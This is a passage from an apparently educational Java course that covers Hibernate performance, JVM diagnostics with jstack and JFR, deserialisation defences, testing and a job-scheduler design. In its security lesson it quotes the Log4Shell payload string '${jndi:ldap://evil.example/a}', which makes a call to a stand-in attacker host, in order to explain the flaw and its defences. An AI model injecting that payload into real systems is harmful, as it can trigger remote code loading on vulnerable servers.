**Dirty checking.** While loading, Hibernate keeps a copy of all values. At the **flush** (before the commit, and before queries that could be affected), it compares each managed entity with its copy and writes an `UPDATE` for the changed ones. So `order.setStatus(PAID)` inside a transaction is saved without `save()`. And with 50,000 managed entities, each flush compares 50,000. For batches, call `flush()` and `clear()` every 50 rows or so.

SQL is normally sent at the flush and not at `persist`. (With an `IDENTITY` key the `INSERT` runs at once, because the database makes the ID.) A constraint error can therefore appear at the commit, far from the line that caused it.

## N+1: the most common slow page
These entities need JPA and were not compiled here:

```java
// JPA: a shop order with its lines
import jakarta.persistence.Entity;
import jakarta.persistence.FetchType;
import jakarta.persistence.GeneratedValue;
import jakarta.persistence.Id;
import jakarta.persistence.ManyToOne;
import jakarta.persistence.OneToMany;
import jakarta.persistence.Table;
import jakarta.persistence.Version;
import java.util.ArrayList;
import java.util.List;

@Entity
@Table(name = "orders")
public class Order {
    @Id @GeneratedValue private Long id;
    @Version private long version;                                   // optimistic locking
    private String status;
    @ManyToOne(fetch = FetchType.LAZY) private Customer customer;    // the default would be EAGER
    @OneToMany(mappedBy = "order") private List<OrderLine> lines = new ArrayList<>();

    protected Order() {}                                             // JPA needs it
    public String customerName() { return customer.getName(); }      // may run SQL!
}

@Entity
class Customer {
    @Id private Long id;
    private String name;
    protected Customer() {}
    String getName() { return name; }
}

@Entity
class OrderLine {
    @Id private Long id;
    @ManyToOne(fetch = FetchType.LAZY) private Order order;
    protected OrderLine() {}
}
```

Load 50 orders and print `customerName()` for each. `customer` is a **lazy proxy**: an empty object that knows only its ID. The first access to each runs one query:

```
select * from orders order by id limit 50            1 query
select * from customer where id = ?                  50 times
```

51 queries at 2 ms each make 102 ms, instead of about 5 ms for one join. With 500 rows it is a second. On your laptop, where the database answers in 0.1 ms, nobody notices.

| Cure | How | Limit |
|---|---|---|
| Fetch join | `select o from Order o join fetch o.customer` | Fetch only one collection per query: two `List` collections usually fail with `MultipleBagFetchException`. With paging over a collection, Hibernate pages **in memory** |
| `@EntityGraph` | The same as an annotation on the repository method | The same |
| Batch fetching | `hibernate.default_batch_fetch_size=50` | 1 + 1 queries for 50 customers. A good default for a whole project |
| **Projection** | `select new com.shop.OrderRow(o.id, c.name) ...` | Best for lists. No entities, no dirty checking |

Find it before the users do: count the statements in an integration test, or watch "queries per request" in your traces.

**`LazyInitializationException`:** you touch a lazy proxy after the transaction has ended. Spring Boot hides this by default with `spring.jpa.open-in-view=true`, which keeps the persistence context open until the JSON is written. The price: queries run during the JSON output, and the connection may be held to the end. Set it to `false`, and load what you need inside the service.

## Optimistic locking
Two people edit the same order. `@Version` adds a condition to each update:

```sql
UPDATE orders SET status = 'PAID', version = 6 WHERE id = 7 AND version = 5;
```

```seq
Asha -> Database: read order 7, version 5
Ben -> Database: read order 7, version 5
Asha -> Database: UPDATE ... WHERE version = 5
Database --> Asha: 1 row, now version 6
Ben -> Database: UPDATE ... WHERE version = 5
Database --> Ben: 0 rows
note: Hibernate throws, Ben must read again
```

Spring turns this into `ObjectOptimisticLockingFailureException`. Answer 409, or load again and retry from the start, in a **new** transaction. If conflicts are the normal case, as for one popular concert, use one atomic `UPDATE stock SET n = n - 1 WHERE id = ? AND n > 0` or a row lock.

## A clean shutdown
Kubernetes first runs the `preStop` hook, if there is one, and then sends `SIGTERM`. If the process still runs 30 seconds (the default) after the beginning, `SIGKILL` follows. The time of the hook counts too. In current Spring Boot, a graceful stop is the default (in versions before 3.4 you had to set `server.shutdown=graceful`):

```timeline
unit s
Kubernetes: 0-5 preStop hook sleeps; 5-6 SIGTERM; 6-30 waits; 30-31! SIGKILL
Load balancer: 0-5! still sends requests; 5-31 pod is removed
App: 0-5 works normally; 5-20 finishes open requests; 20-22 closes pools
```

1. Removing the pod from the balancer takes a few seconds. So the `preStop` hook only sleeps, about 5 s, and the app goes on working.
2. The server takes no new requests and finishes the open ones, up to `spring.lifecycle.timeout-per-shutdown-phase` (30 s by default).
3. Consumers stop, then the thread pools, then HikariCP. Spring stops beans in the reverse order of creation.
4. The sum of all this must be **shorter** than `terminationGracePeriodSeconds`. With both at 30 s, the kill comes too early. Take 20 s for Spring and 40 s for the pod.

**For system design:** say where the connection limit is. "20 pods with 10 connections each are 200, so I put PgBouncer in front" is a sentence that interviewers remember.

```real
Where: A marketplace with 20 pods and one PostgreSQL primary with 8 cores. The page "my orders" is the most used one.
Problem: The page was slow only for good customers. It ran 1 + N queries, and good customers have 300 orders. The team raised the pool from 10 to 50, and the database got slower for everybody.
Fix: A projection with one join and paging: 2 queries instead of 301. The pool went back to 10. Now a test fails if a page needs more than 5 statements.
Problem: At each deployment, some users saw "502 Bad Gateway". The app stopped at once at SIGTERM, while the balancer still sent requests for 3 seconds.
Fix: A `preStop` sleep of 5 s and a graceful stop with 20 s, inside a grace period of 40 s.
Story: The HikariCP documentation describes a demonstration by Oracle's Real-World Performance group. Making the connection pool smaller, down to 96 connections from 2,048, and changing nothing else, cut the response time of the application from about 100 ms to about 2 ms. | https://github.com/brettwooldridge/HikariCP/wiki/About-Pool-Sizing
```

@@lesson Diagnosis: from the alert to the line of code
A JVM is one of the easiest programs to look into while it runs. The tools are part of the JDK and safe enough for production. Take the evidence **before** you restart, because a restart deletes it.

## The toolbox
| Question | Command | Cost |
|---|---|---|
| Which JVMs run here? | `jcmd` | None |
| What are all threads doing? | `jstack <pid>` or `jcmd <pid> Thread.print` | A pause of some milliseconds |
| Virtual threads too | `jcmd <pid> Thread.dump_to_file -format=json t.json` | Small |
| Which classes fill the heap? | `jcmd <pid> GC.class_histogram` | **Full GC pause** |
| Everything in the heap | `jcmd <pid> GC.heap_dump file.hprof` | Pause of seconds per GB |
| Memory outside the heap | `jcmd <pid> VM.native_memory summary` | Needs a start flag |
| Which flags are active? | `jcmd <pid> VM.flags` | None |
| What happened in the last minutes? | `jcmd <pid> JFR.dump filename=a.jfr` | Small. Needs a recording that already runs, see below |
| What happens in the next minute? | `jcmd <pid> JFR.start duration=60s filename=a.jfr` | About 1% |
| Flame graph with native code | async-profiler | About 1 to 2% |

`jmap -histo` and `jmap -dump` do the same as the `GC.` commands. The manual calls `jmap` experimental and unsupported, so prefer `jcmd`.

In a slim container there may be no JDK, or only a JRE. Prepare this before the incident: put `jcmd` into the image, or use `kubectl debug` with a JDK image that shares the process namespace. And keep a JFR recording running all the time, with a limit:

```bash
java -XX:StartFlightRecording=maxage=30m,maxsize=200m,dumponexit=true,filename=/dumps/ \
     -jar app.jar
```

## A thread dump, line by line
A test program with a busy loop, a deadlock and three requests that wait for a slow report. The report lock is a `Semaphore` object, but the program uses it with `synchronized`, like any plain object. That is why the waiting threads are `BLOCKED` and not parked. Real output of `jstack` on JDK 25, shortened:

```
"price-1" #26 [48304] daemon prio=5 os_prio=0 cpu=2031.25ms elapsed=2.11s tid=0x000001d47d15e180 nid=48304 runnable
   java.lang.Thread.State: RUNNABLE
	at Diag.priceLoop(Diag.java:6)

"report-1" #29 [34296] daemon prio=5 os_prio=0 cpu=0.00ms elapsed=2.11s ... waiting on condition
   java.lang.Thread.State: TIMED_WAITING (sleeping)
	at java.lang.Thread.sleepNanos0(Native Method)
	at Diag.slowReport(Diag.java:8)
	- locked <0x0000000705a00b60> (a java.util.concurrent.Semaphore)

"http-1" #35 [28912] daemon prio=5 os_prio=0 cpu=0.00ms elapsed=2.05s ... waiting for monitor entry
   java.lang.Thread.State: BLOCKED (on object monitor)
	at Diag.needReport(Diag.java:9)
	- waiting to lock <0x0000000705a00b60> (a java.util.concurrent.Semaphore)

"worker-1" #38 [1780] daemon prio=5 os_prio=0 cpu=0.00ms elapsed=2.05s ... waiting on condition
   java.lang.Thread.State: WAITING (parking)
	- parking to wait for  <0x0000000705a2fd00> (a ...AbstractQueuedSynchronizer$ConditionObject)
```

| Part | Meaning |
|---|---|
| `"price-1"` | The name. That is why you name your pools |
| `[48304]`, `nid=48304` | Thread ID of the operating system. Match it with `top -H`. Older versions print it in hex |
| `cpu=2031ms elapsed=2.11s` | CPU time and age. 2.03 of 2.11 s: this thread **uses a full core** |
| `RUNNABLE` | On the CPU or in a kernel call. Look at `cpu=` to know which |
| `BLOCKED` ... `waiting to lock <...b60>` | Wants a monitor. **Search for `locked <...b60>`**: `report-1` has it |
| `WAITING (parking)` at a queue | An idle worker. Normal, ignore it |
| First `at` line | Where it is now. Read downwards to find your own code |

One dump is a photo. Take **three, with 5 seconds between them**. A thread at the same place in all three is stuck or busy there.

`jstack` finds deadlocks itself and prints them at the end:

```
Found one Java-level deadlock:
"transfer-1":
  waiting to lock monitor (object 0x0000000705a01148, a java.lang.Object),
  which is held by "transfer-2"
"transfer-2":
  waiting to lock monitor (object 0x0000000705a01158, a java.lang.Object),
  which is held by "transfer-1"
```

## Symptoms and first steps
| Symptom | Likely | First command | What proves it |
|---|---|---|---|
| CPU 100%, requests slow | Hot loop, regex, JSON, or GC | `top -H -p <pid>` | GC threads on top: heap. Your threads: thread dump |
| CPU low, requests slow | Waiting for a lock, pool or service | Three thread dumps | Many threads at the same line |
| Regular short stops | GC or CPU throttling | GC log, `cpu.stat` of the cgroup | Pauses at the same time |
| Memory grows, `OutOfMemoryError` | Leak | Heap dump | Dominator tree |
| Exit code 137, no error in the log | Memory outside the heap | Native memory summary | Heap fine, process large |
| Slow only after a start | Class loading, JIT, cold caches | JFR | Many compilations |

```flow
Alert > CPU high or low? > high: top -H, then profile > low: three thread dumps > who holds what the others wait for?
```

### 1. High CPU
```bash
top -H -p 4711                 # the thread 48304 uses 98%
jcmd 4711 Thread.print > d.txt # look for [48304] or nid=48304
```

In our dump this is `price-1` at `Diag.java:6`. When many threads share the load, use a profiler. A JFR recording of the same program, read with the JDK's own tool:

```bash
jcmd 4711 JFR.start duration=60s filename=d.jfr settings=profile
jfr view hot-methods d.jfr
jfr view allocation-by-class d.jfr
```

```
Method                                                           Samples Percent
Diag.priceLoop()                                                     242  82.31%
jdk.internal.util.DecimalDigits.uncheckedGetCharsLatin1(...)          46  15.65%

Object Type         Allocation Pressure
byte[]                           94.03%
java.lang.String                  5.97%
```

The loop builds strings from numbers with `+=`. The profile shows both faces of it: time and garbage. In a **flame graph**, the width of a box is the share of time, and the height is only the call depth. Look for wide flat tops.

### 2. Deadlock
Requests hang for ever, CPU is at zero. `jstack` names the two threads and the lines. Only a restart helps now. Then fix the lock order, or use `tryLock` with a time limit.

### 3. Long GC pauses
The log says what kind. `Pause Full`: the heap is too small or leaks. `Pause Young` with a long `Evacuate Collection Set`: too many survivors. `Real` much larger than `User`: no CPU. Then go back to the lesson about collectors.

### 4. Pool is exhausted
Log: `Connection is not available, request timed out after 3000ms (total=10, active=10, idle=0, waiting=43)`. The message is about the victim. Ask who **has** the 10 connections: in the thread dump, find the threads below a `@Transactional` method. Are they in a query, in an HTTP call, or waiting for a lock? A slow query needs an index, an HTTP call must leave the transaction, and a connection that nobody uses is a leak.

### 5. OOMKilled in Kubernetes
`kubectl describe pod` shows `OOMKilled` and 137. Compare the heap limit with the pod limit and use Native Memory Tracking. The arithmetic is in the lesson on memory areas.

### 6. Slow start
Take thread dumps during the start, count the loaded classes with `-Xlog:class+load`, or use the `startup` endpoint of Spring Boot Actuator. Typical: a database migration, thousands of scanned classes, a remote configuration server that answers slowly, or simply half a CPU. Then the AOT cache.

## A method that works under stress
```flow
Protect users: roll back or take the pod out > collect: 3 thread dumps, GC log, JFR, heap dump > one hypothesis > one test that could prove it wrong > fix > a metric that would have found it
```

**Safepoint bias.** Some older profilers can only look at threads at a safepoint, so they blame the wrong method. JFR and async-profiler largely avoid this problem. On Linux, Java 25 also has an experimental JFR mode that samples by CPU time (JEP 509).

**What to put on the dashboard**: heap after GC (not heap used), GC pause p99, allocation rate, threads by state, pool active and waiting, container memory and throttled time, and age of the last success for each job.

**Python** has `py-spy dump` and `py-spy record`, **C++** has `gdb` and `perf`, **Go** has `pprof` built in. The method is the same.

```real
Where: A ticket platform, 30 pods with a limit of 2 CPUs each on machines with 32 cores.
Problem: Every few minutes some requests took over a second, but the longest GC pause was 90 ms. The graphs of throttled CPU time showed peaks at the same moments.
Fix: An old Java 8 build did not see the container limit and started GC threads for 32 cores. They used up the quota in milliseconds, and the kernel stopped the whole process until the next period. An update to a current Java solved it. Until then: `-XX:ParallelGCThreads=2`.
Problem: At 2 a.m. an engineer restarted all pods to "fix" a hang. It came back every night for a week, and there was no evidence.
Fix: A script that takes a pod out of the balancer, writes three thread dumps, a histogram and the JFR file to storage, and only then restarts. Finding it from the first dump took ten minutes: a nightly export held a lock.
Story: LinkedIn investigated a Java program in a Linux control group that stopped for about 2.9 seconds, although the GC pause in the log took only 0.12 seconds. The many GC threads had used up the CPU quota of the group, so the scheduler did not let any of its threads run. | https://www.linkedin.com/blog/engineering/archive/application-pauses-when-running-jvm-inside-linux-control-groups
```

@@lesson Security and testing in Java services
Two subjects that decide whether an interviewer trusts you with production: attacks that are special to Java, and tests that find the bugs of the last lessons.

## Deserialisation: when data becomes behaviour
Java can turn an object into bytes (`Serializable`) and back with `ObjectInputStream.readObject()`. The danger: **the bytes decide which classes are created**. Not you.

```seq
Attacker -> Service: bytes that describe strange objects
Service -> ObjectInputStream: readObject()
ObjectInputStream -> Class path: load the class named in the bytes
Class path --> ObjectInputStream: a harmless library class
ObjectInputStream -> Library class: its readObject runs and calls others
note: The cast to Order comes only now. Too late
```

An attacker looks for library classes whose `readObject`, `hashCode` or `compareTo` do something useful, and connects them to a **gadget chain** that ends in running a command. Your code does not have to use these classes. They only need to be on the class path.

| Defence | Detail |
|---|---|
| **Do not use it** | JSON or Protocol Buffers to a class that you name |
| Filter | An allow-list for classes, with limits for depth and size (Java 9, JEP 290). For the whole JVM: `-Djdk.serialFilter=...` |
| Watch the relatives | Jackson with default typing, XStream and old YAML loaders have the same problem |

A filter at work:

```java
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InvalidClassException;
import java.io.ObjectInputFilter;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.Serializable;

public class Filter {
    record Order(long id, String item) implements Serializable {}
    record Evil(String command) implements Serializable {}

    static byte[] write(Object o) throws IOException {
        var out = new ByteArrayOutputStream();
        try (var oos = new ObjectOutputStream(out)) { oos.writeObject(o); }
        return out.toByteArray();
    }

    static Object read(byte[] data) throws IOException, ClassNotFoundException {
        try (var in = new ObjectInputStream(new ByteArrayInputStream(data))) {
            in.setObjectInputFilter(ObjectInputFilter.Config.createFilter(
                    "Filter$Order;java.base/*;maxdepth=5;maxbytes=10000;!*"));   // !* rejects all others
            return in.readObject();
        }
    }

    public static void main(String[] args) throws Exception {
        System.out.println(read(write(new Order(7, "tea"))));
        try {
            read(write(new Evil("rm")));
        } catch (InvalidClassException e) {
            System.out.println("stopped: " + e.getMessage());
        }
    }
}
```

```
Order[id=7, item=tea]
stopped: filter status: REJECTED
```

## Log4Shell: one log line runs foreign code
In December 2021 the library Log4j 2 had this fault (CVE-2021-44228), rated 10.0 of 10. A message that contained `${jndi:ldap://evil.example/a}` was not just printed. Log4j looked for `${...}` in the message, asked the server of the attacker, and loaded code from there.

```flow
HTTP header with ${jndi:...} > log.info("agent {}", header) > Log4j replaces the expression > LDAP request to the attacker > code is loaded and runs
```

What to learn from it for a design:

- **Know your dependencies.** The first question was "where do we use it?", and many teams needed days to answer. A **software bill of materials** (SBOM) and a scanner in the build answer in seconds.
- **Limit outgoing connections.** An order service has no reason to talk to an unknown LDAP server. An outgoing firewall rule would have broken the chain.
- **Be able to release within hours**, for all services.

Other points for a review:

| Risk | In Java |
|---|---|
| SQL injection | `PreparedStatement` or `:param` in JPQL. String building is the bug, even inside JPQL |
| XML entities | Switch external entities off in every XML parser |
| Path traversal | `base.resolve(name).normalize().startsWith(base)` before reading |
| Weak random numbers | `SecureRandom` for tokens, never `Random` |
| Secrets in dumps | A heap dump contains passwords and tokens. Protect the files |
| Actuator endpoints | `/actuator/heapdump` and `/actuator/env` must not be reachable from outside |

The **Security Manager**, in old books the way to lock code in, is deprecated since 17 and permanently disabled since 24. Isolation is now the job of the container.

## Tests: which level finds which bug
```layers
End to end | few. The whole system. Slow, finds wrong wiring
Integration | some. Real database in a container. Finds SQL, transaction and mapping errors
Unit | many. One class, milliseconds. Finds wrong rules
```

**JUnit** is the runner. JUnit 6 is current and needs Java 17. The programming model is the same as in JUnit 5 (`org.junit.jupiter`), which many projects still use. **Mockito** makes stand-ins for dependencies.

This test needs JUnit and Mockito and was not run here:

```java
// Spring project, unit test without Spring: fast
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.mockito.InjectMocks;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;

@ExtendWith(MockitoExtension.class)
class CheckoutTest {
    interface Payments { String charge(long cents); }
    interface Mail { void receipt(String paymentId); }

    static class Checkout {
        private final Payments payments;
        private final Mail mail;
        Checkout(Payments payments, Mail mail) { this.payments = payments; this.mail = mail; }
        static long withTax(long cents, int percent) { return cents + Math.round(cents * percent / 100.0); }
        String pay(long cents) {
            String id = payments.charge(cents);
            mail.receipt(id);
            return id;
        }
    }

    @Mock Payments payments;
    @Mock Mail mail;
    @InjectMocks Checkout checkout;

    @ParameterizedTest
    @CsvSource({"100, 20, 120", "99, 20, 119", "0, 20, 0"})
    void addsTax(long cents, int percent, long expected) {
        assertEquals(expected, Checkout.withTax(cents, percent));
    }

    @Test
    void sendsNoReceiptWhenPaymentFails() {
        when(payments.charge(500)).thenThrow(new IllegalStateException("declined"));
        assertThrows(IllegalStateException.class, () -> checkout.pay(500));
        verify(mail, never()).receipt("p1");
    }
}
```

Do the arithmetic for the second row: 99 × 20 / 100 = 19.8, rounded 20, plus 99 is 119. Rounding is exactly where such tests find something.

The last line hides a weakness that is common in real tests: it checks only that no receipt was sent for `"p1"`. `verifyNoInteractions(mail)` is stronger.

**Do not mock what you do not own.** A mock of the database says what you *believe* the database does. For the real answers, start the real one with **Testcontainers** (a sketch, not run here):

```
@Testcontainers
@SpringBootTest
class OrderRepositoryIT {
    @Container @ServiceConnection
    static PostgreSQLContainer postgres = new PostgreSQLContainer("postgres:17");

    @Autowired OrderService service;
    @Autowired OrderRepository orders;

    @Test void importIsAllOrNothing() {
        assertThrows(RuntimeException.class, () -> service.importAll(rowsWithOneBad()));
        assertEquals(0, orders.count());      // finds the self-invocation bug
    }
}
```

`@ServiceConnection` (Spring Boot 3.1) sets the address of the container in the configuration. Do not put `@Transactional` on this test: it would roll everything back at the end, and the bug would hide. H2 instead of PostgreSQL is faster, but it has other locks, other types and other SQL.

For code with threads: use a `CountDownLatch` to start all threads at once, never `Thread.sleep` to wait. Wait for a condition with Awaitility. For the memory model itself, OpenJDK has a tool, **jcstress**.

**Python** has the same deserialisation hole in `pickle`. **C and C++** do not have it in this form, but have memory errors instead, which are more dangerous still.

```real
Where: An insurance company with 80 Java services, some of them ten years old.
Problem: An old service took Java objects over HTTP from a desktop program. A security test sent a gadget chain and could run commands on the server, before any login check.
Fix: On the same day, a JVM-wide filter with an allow-list, without any code change. Later, JSON instead of Java objects.
Problem: All 1,400 unit tests were green, and the release still lost data: a batch was half saved after an error. The tests used a mock of the repository, and a mock does not know transactions.
Fix: About 60 integration tests with PostgreSQL in a container for everything that touches SQL or a transaction. They need two minutes in the build.
Story: The Log4j project lists CVE-2021-44228 with the highest score, 10.0. Whoever can control a log message can run code loaded from an LDAP server. The fix for Java 8 came in version 2.15.0, was incomplete in some configurations, and was followed by 2.16.0. | https://logging.apache.org/security.html
```

@@lesson Coding round, a job scheduler in modern Java, and when to choose Java
In a Java interview you write code in an editor without help. It counts that you pick the right collection quickly and can say why. Then comes a small design. This lesson does both, and ends with the question "why Java at all?".

## Three problems that show you know the library
1. **Words by frequency**: the k most frequent words. A map counts, and a heap of size k keeps the best. O(n log k), better than sorting everything.
2. **Merge intervals**: free and busy times. Sort by start, then go through once.
3. **First character that is not repeated**: a `LinkedHashMap` counts and remembers the order.

```java
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.Deque;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.PriorityQueue;

public class Coding {
    static List<String> topK(String[] words, int k) {
        Map<String, Integer> count = new HashMap<>();
        for (String w : words) count.merge(w, 1, Integer::sum);
        // Worst first: small count, and for the same count the later word in the alphabet
        Comparator<String> worstFirst = Comparator.<String>comparingInt(count::get)
                .thenComparing(Comparator.reverseOrder());
        PriorityQueue<String> best = new PriorityQueue<>(worstFirst);
        for (String w : count.keySet()) {
            best.add(w);
            if (best.size() > k) best.poll();
        }
        List<String> result = new ArrayList<>();
        while (!best.isEmpty()) result.add(best.poll());
        Collections.reverse(result);
        return result;
    }

    static int[][] merge(int[][] intervals) {
        int[][] sorted = intervals.clone();
        Arrays.sort(sorted, Comparator.comparingInt(i -> i[0]));      // not a[0] - b[0]: that can overflow
        Deque<int[]> out = new ArrayDeque<>();
        for (int[] next : sorted) {
            int[] last = out.peekLast();
            if (last != null && next[0] <= last[1]) last[1] = Math.max(last[1], next[1]);
            else out.addLast(next.clone());                           // do not change the caller's array
        }
        return out.toArray(int[][]::new);
    }

    static char firstSingle(String s) {
        Map<Character, Integer> count = new LinkedHashMap<>();
        for (char c : s.toCharArray()) count.merge(c, 1, Integer::sum);
        for (var e : count.entrySet()) if (e.getValue() == 1) return e.getKey();
        return '-';
    }

    public static void main(String[] args) {
        System.out.println(topK("tea milk tea rice milk tea salt".split(" "), 2));
        System.out.println(Arrays.deepToString(merge(new int[][] {{8, 10}, {1, 4}, {3, 6}, {6, 7}})));
        System.out.println(firstSingle("stress") + " " + firstSingle("aabb"));
    }
}
```

```
[tea, milk]
[[1, 7], [8, 10]]
t -
```

Say the traps aloud: compare `Integer` values with `equals`, or unbox them as `e.getValue() == 1` does. `a - b` in a comparator can overflow. A `char` is a UTF-16 unit, so an emoji is two of them.

## Design round: a job scheduler inside one process
**Task.** "Run jobs after a delay. Allow cancelling. Retry after a failure. No more than n jobs at once."

**Questions first.** Must jobs survive a restart? (No. Otherwise we need a table.) Is a job allowed to run late? (Yes, some milliseconds.) What does cancel mean for a job that runs already? (It finishes, but is not repeated.) Can two jobs have the same ID? (No.)

**Parts:**

```graph
node Caller 0 0 user
node DelayQueue 1 0 queue
node Timer thread 2 0
node Virtual threads 2 1
node Map of live jobs 0 1 store
Caller -> DelayQueue: schedule
Caller -> Map of live jobs: ID is unique
DelayQueue -> Timer thread: due jobs
Timer thread -> Virtual threads: after a permit
Virtual threads --> DelayQueue: retry later
```

- A `DelayQueue` is a heap ordered by time. `take()` sleeps until the first entry is due. So nobody asks "is it time yet?" in a loop.
- The time is `System.nanoTime()`, not the wall clock. A clock correction must not start all jobs at once.
- A `Semaphore` limits the parallel jobs. Virtual threads are cheap, the things behind them are not.
- The answer of a job is a **sealed type**: done, retry after some time, or failed for ever. The compiler checks that all cases are handled.

```java
import java.time.Duration;
import java.util.Map;
import java.util.Objects;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.DelayQueue;
import java.util.concurrent.Delayed;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Semaphore;
import java.util.concurrent.ThreadLocalRandom;
import java.util.concurrent.TimeUnit;

public final class JobScheduler implements AutoCloseable {
    public sealed interface Outcome permits Done, Retry, Failed {}
    public record Done() implements Outcome {}
    public record Retry(Duration after) implements Outcome {}
    public record Failed(String reason) implements Outcome {}

    @FunctionalInterface
    public interface Job { Outcome run(int attempt) throws Exception; }

    private record Entry(String id, Job job, int attempt, long dueNanos) implements Delayed {
        @Override public long getDelay(TimeUnit unit) {
            return unit.convert(dueNanos - System.nanoTime(), TimeUnit.NANOSECONDS);
        }
        @Override public int compareTo(Delayed other) {
            return Long.signum(dueNanos - ((Entry) other).dueNanos);      // right even if nanoTime wraps
        }
    }

    private final DelayQueue<Entry> queue = new DelayQueue<>();
    private final Map<String, Entry> live = new ConcurrentHashMap<>();
    private final ExecutorService workers = Executors.newVirtualThreadPerTaskExecutor();
    private final Semaphore permits;
    private final int maxAttempts;
    private final Thread timer = Thread.ofPlatform().name("job-timer").unstarted(this::loop);

    private JobScheduler(int maxParallel, int maxAttempts) {
        this.permits = new Semaphore(maxParallel);
        this.maxAttempts = maxAttempts;
    }

    public static JobScheduler start(int maxParallel, int maxAttempts) {
        JobScheduler s = new JobScheduler(maxParallel, maxAttempts);
        s.timer.start();                                  // after the constructor: "this" does not escape
        return s;
    }

    public boolean schedule(String id, Job job, Duration delay) {
        Entry e = new Entry(id, job, 1, System.nanoTime() + delay.toNanos());
        if (live.putIfAbsent(id, e) != null) return false;
        queue.add(e);
        return true;
    }

    /** After true, the job is not repeated. A run that has just begun goes on to its end. */
    public boolean cancel(String id) {
        Entry e = live.remove(id);
        if (e == null) return false;
        queue.remove(e);
        return true;
    }

    private void loop() {
        try {
            while (true) {
                Entry e = queue.take();
                permits.acquire();
                workers.execute(() -> runOne(e));
            }
        } catch (InterruptedException stop) {
            // close() wants us to end
        }
    }

    private void runOne(Entry e) {
        try {
            if (live.get(e.id()) != e) return;            // cancelled meanwhile
            Outcome outcome;
            try {
                outcome = Objects.requireNonNull(e.job().run(e.attempt()), "job returned null");
            } catch (Exception ex) {
                if (ex instanceof InterruptedException) Thread.currentThread().interrupt();   // keep the signal
                outcome = new Retry(backoff(e.attempt()));
            } catch (Error err) {                         // the JVM is in trouble: no retry, do not hide it
                giveUp(e, err.toString());
                throw err;
            }
            switch (outcome) {
                case Done() -> live.remove(e.id(), e);
                case Failed(String reason) -> giveUp(e, reason);
                case Retry r when e.attempt() >= maxAttempts -> giveUp(e, "no attempts left");
                case Retry(Duration after) -> {
                    Entry next = new Entry(e.id(), e.job(), e.attempt() + 1, System.nanoTime() + after.toNanos());
                    if (live.replace(e.id(), e, next)) queue.add(next);   // false: cancelled during the run
                }
            }
        } finally {
            permits.release();
        }
    }

    private void giveUp(Entry e, String reason) {
        live.remove(e.id(), e);
        System.err.println("job " + e.id() + " failed: " + reason);
    }

    static Duration backoff(int attempt) {
        long base = 100L << Math.min(attempt - 1, 6);     // 100, 200, 400 ... 6400 ms
        return Duration.ofMillis(base / 2 + ThreadLocalRandom.current().nextLong(base / 2 + 1));
    }

    @Override public void close() {
        timer.interrupt();
        try {
            timer.join();
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
        workers.close();                                  // waits for running jobs
    }

    public static void main(String[] args) throws InterruptedException {
        try (JobScheduler s = JobScheduler.start(2, 3)) {
            s.schedule("mail", n -> { System.out.println("mail, attempt " + n);
                                      return n < 2 ? new Retry(Duration.ofMillis(50)) : new Done(); }, Duration.ofMillis(50));
            s.schedule("bad", n -> { throw new IllegalStateException("always"); }, Duration.ofMillis(10));
            s.schedule("never", n -> { System.out.println("never printed"); return new Done(); }, Duration.ofMillis(300));
            System.out.println("same ID: " + s.schedule("mail", n -> new Done(), Duration.ZERO));
            System.out.println("cancel: " + s.cancel("never"));
            Thread.sleep(1000);
        }
        System.out.println("closed");
    }
}
```

```
same ID: false
cancel: true
mail, attempt 1
mail, attempt 2
job bad failed: no attempts left
closed
```

The states of one job:

```graph
node waiting 0 0
node running 1 0
node done 2 0
node cancelled 0 1
node failed 2 1 bad
waiting -> running: due, permit free
running --> waiting: retry after backoff
running -> done: Done
waiting -> cancelled: cancel
running -> failed: no attempts left
```

**Questions that follow:**

| Question | Answer |
|---|---|
| Cancel comes between `take` and `run` | `runOne` compares with `live`. The entry is gone, so nothing starts |
| All permits are used | The timer waits. Due jobs start late, but nothing is lost. A metric for the delay shows it |
| Cost of cancel | `queue.remove` is O(n). For very many jobs, only mark them and skip them later |
| Restart of the process | All jobs are lost. For real jobs: a table, `SELECT ... FOR UPDATE SKIP LOCKED`, and idempotent jobs |
| Ten servers | Each has its own scheduler. The table decides who gets a job |
| How do you test it? | Replace the time source with a clock you can move. The demo above uses real time only to stay short |

## Java, Python, Go or C++?
| | Java | Python | Go | C++ |
|---|---|---|---|---|
| Calculation | Fast after warm-up | Slow, fast through libraries | Fast | Fastest |
| Memory per service | 200 MB and more is usual | 50 to 200 MB | 10 to 50 MB | You decide |
| Start | Seconds, less with AOT or native | Fast | Milliseconds | Milliseconds |
| Many connections | Virtual threads, Netty | `asyncio` | Goroutines | Libraries |
| Worst pauses | GC, below 1 ms with ZGC | Small, but one lock for bytecode in normal builds | GC, usually below 1 ms | None |
| Strong in | Large business systems, Kafka, Spark, Android | Data, AI, scripts | Network services, tools, Kubernetes | Engines, games, trading, embedded |
| Weak in | Small tools, tiny containers | CPU work in threads | Rich domain models | Speed of development, memory safety |

The memory and start values are rough experience values for small services, so measure your own.

A good answer in the interview: "The request path mostly waits for the database, so the language does not decide the latency. I choose Java because the team knows it, and Spring, Hibernate and the Kafka client are mature. The model service is in Python, because the libraries are there. I would take Go for the small agent on each server, because it starts at once and needs 20 MB."

```real
Where: A company with a Java platform wants a small program on each of 4,000 servers that collects metrics.
Problem: The first version in Java took 250 MB per server. Over 4,000 servers this is one terabyte of memory for a helper.
Fix: The agent was written again in Go and takes 25 MB. The server side, with its rules and tables, stayed in Java. Choosing per part is normal. Choosing a new language for every service is not, because somebody must be able to repair it at night.
Problem: In a design round, a candidate said "Java is slow, so I take C++" for an order API. The interviewer asked which of the 80 ms are Java. It was 3 ms, and the database had the rest.
